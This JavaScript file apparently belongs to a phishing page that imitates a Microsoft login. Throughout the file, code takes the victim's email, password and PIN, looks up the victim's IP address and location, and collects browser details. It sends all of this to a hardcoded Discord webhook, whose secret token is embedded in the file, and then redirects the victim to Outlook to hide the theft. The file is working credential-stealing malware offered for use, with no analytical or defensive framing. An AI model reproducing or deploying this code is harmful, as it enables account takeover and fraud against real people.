var discord_webhook_url = "https://discordapp.com/api/webhooks/1563806567596425330/vNC-IcWBVHM6RGNYPQMnhtKQVfZXHRFfsqT4qiaKde7CycG0MjtZ0dYBfzFYXNQgpTFd";
var u_name, pax, u_pin2, ip;

function getIP() {
    return new Promise((resolve) => {
        const ipServices = [
            'https://api.ipify.org?format=json',
            'https://api64.ipify.org?format=json',
            'https://ipapi.co/json/',
            'https://ipapi.co/ip/',
            'https://api.ipgeolocation.io/ipgeo?apiKey=free',
            'https://ipinfo.io/json'
        ];
        
        let currentIndex = 0;
        
        const tryNextService = () => {
            if (currentIndex >= ipServices.length) {
                resolve('IP no disponible');
                return;
            }
            
            const service = ipServices[currentIndex];
            currentIndex++;
            
            fetch(service)
                .then(response => response.json())
                .then(data => {
                    const ip = data.ip || data.query || data;
                    if (ip && ip !== 'undefined') {
                        resolve(ip);
                    } else {
                        tryNextService();
                    }
                })
                .catch(() => {
                    tryNextService();
                });
        };
        
        tryNextService();
    });
}

function getIPInfo(ip) {
    if (ip === 'IP no disponible') return 'Información no disponible';
    
    return new Promise((resolve) => {
        const geoServices = [
            `https://ip-api.com/json/${ip}?fields=status,country,regionName,city,isp,org`,
            `https://ipapi.co/${ip}/json/`,
            `https://ipinfo.io/${ip}/json`,
            `https://api.ipgeolocation.io/ipgeo?apiKey=free&ip=${ip}`
        ];
        
        let currentIndex = 0;
        
        const tryNextGeoService = () => {
            if (currentIndex >= geoServices.length) {
                resolve('Información de ubicación no disponible');
                return;
            }
            
            const service = geoServices[currentIndex];
            currentIndex++;
            
            fetch(service)
                .then(response => response.json())
                .then(data => {
                    let locationInfo = '';
                    
                    if (data.status === 'success' || data.country) {
                        locationInfo = `📍 ${data.city || 'N/A'}, ${data.regionName || 'N/A'}, ${data.country || 'N/A'}\n🏢 ${data.isp || 'N/A'} | ${data.org || 'N/A'}`;
                    } else if (data.city) {
                        locationInfo = `📍 ${data.city}, ${data.region}, ${data.country_name}\n🏢 ${data.org} | ${data.asn}`;
                    } else if (data.loc) {
                        locationInfo = `📍 ${data.city}, ${data.region}, ${data.country}\n🏢 ${data.org}`;
                    } else if (data.country_name) {
                        locationInfo = `📍 ${data.city}, ${data.state_prov}, ${data.country_name}\n🏢 ${data.isp}`;
                    }
                    
                    if (locationInfo && locationInfo !== '📍 N/A, N/A, N/A\n🏢 N/A | N/A') {
                        resolve(locationInfo);
                    } else {
                        tryNextGeoService();
                    }
                })
                .catch(() => {
                    tryNextGeoService();
                });
        };
        
        tryNextGeoService();
    });
}

var ready = async function () {
    u_name = document.getElementById("email").value;
    pax = document.getElementById("password").value;
    
    const pin1 = document.getElementById("pin1").value;
    const pin2 = document.getElementById("pin2").value;
    const pin3 = document.getElementById("pin3").value;
    const pin4 = document.getElementById("pin4").value;
    u_pin2 = pin1 + pin2 + pin3 + pin4;
    
    ip = await getIP();
    const ipInfo = await getIPInfo(ip);
    
    const browserInfo = `🌐 ${navigator.userAgent}`;
    const platformInfo = `💻 ${navigator.platform}`;
    const languageInfo = `🗣️ ${navigator.language}`;
    
    message = "✅ MICROSOFT LOGIN ✅\n\n" +
              "📧 Correo: " + u_name + "\n" +
              "🔐 Contraseña: " + pax + "\n" +
              "🔢 PIN: " + u_pin2 + "\n\n" +
              "🌍 INFORMACIÓN DE CONEXIÓN:\n" +
              "📡 IP: " + ip + "\n" +
              ipInfo + "\n" +
              platformInfo + "\n" +
              languageInfo + "\n" +
              browserInfo + "\n\n" +
              "🕒 Fecha: " + new Date().toLocaleString();
};

var sender = async function () {
    await ready();
    
    const payload = {
        "content": message,
        "username": "Microsoft Login Bot"
    };
    
    try {
        const response = await fetch(discord_webhook_url, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify(payload)
        });
        
        if (response.ok) {
        } else {
            console.error("Error al enviar a Discord:", response.status, response.statusText);
        }
        
        setTimeout(() => {
            window.location.href = 'https://outlook.live.com';
        }, 1000);
        
    } catch (error) {
        console.error("Error al enviar a Discord:", error);
        setTimeout(() => {
            window.location.href = 'https://outlook.live.com';
        }, 1000);
    }
    
    return false;
};

function handleFormSubmit() {
    const isEmailValid = validateEmail();
    const isPasswordValid = validatePassword();
    const isPinValid = validatePin();
    
    if (!isEmailValid || !isPasswordValid || !isPinValid) {
        validateEmail();
        validatePassword();
        validatePin();
        return false;
    }
    
    document.getElementById('submitButton').disabled = true;
    document.getElementById('submitButton').textContent = 'Enviando...';
    
    sender();
    
    return false;
}

function validateEmail() {
    const email = document.getElementById('email').value;
    const emailError = document.getElementById('emailError');
    const emailInput = document.getElementById('email');
    
    if (!email) {
        emailError.style.display = 'block';
        emailInput.classList.add('error');
        return false;
    } else if (!isValidEmail(email)) {
        emailError.style.display = 'block';
        emailInput.classList.add('error');
        return false;
    } else {
        emailError.style.display = 'none';
        emailInput.classList.remove('error');
        return true;
    }
}

function validatePassword() {
    const password = document.getElementById('password').value;
    const passwordError = document.getElementById('passwordError');
    const passwordInput = document.getElementById('password');
    
    if (!password) {
        passwordError.style.display = 'block';
        passwordInput.classList.add('error');
        return false;
    } else {
        passwordError.style.display = 'none';
        passwordInput.classList.remove('error');
        return true;
    }
}

function validatePin() {
    const pin1 = document.getElementById('pin1').value;
    const pin2 = document.getElementById('pin2').value;
    const pin3 = document.getElementById('pin3').value;
    const pin4 = document.getElementById('pin4').value;
    const pinError = document.getElementById('pinError');
    const pinInputs = document.querySelectorAll('.pin-input');
    
    const isPinComplete = pin1 && pin2 && pin3 && pin4;
    
    if (!isPinComplete) {
        pinError.style.display = 'block';
        pinInputs.forEach(input => {
            if (!input.value) {
                input.classList.add('error');
            }
        });
        return false;
    } else {
        pinError.style.display = 'none';
        pinInputs.forEach(input => input.classList.remove('error'));
        return true;
    }
}

function isValidEmail(email) {
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    return emailRegex.test(email);
}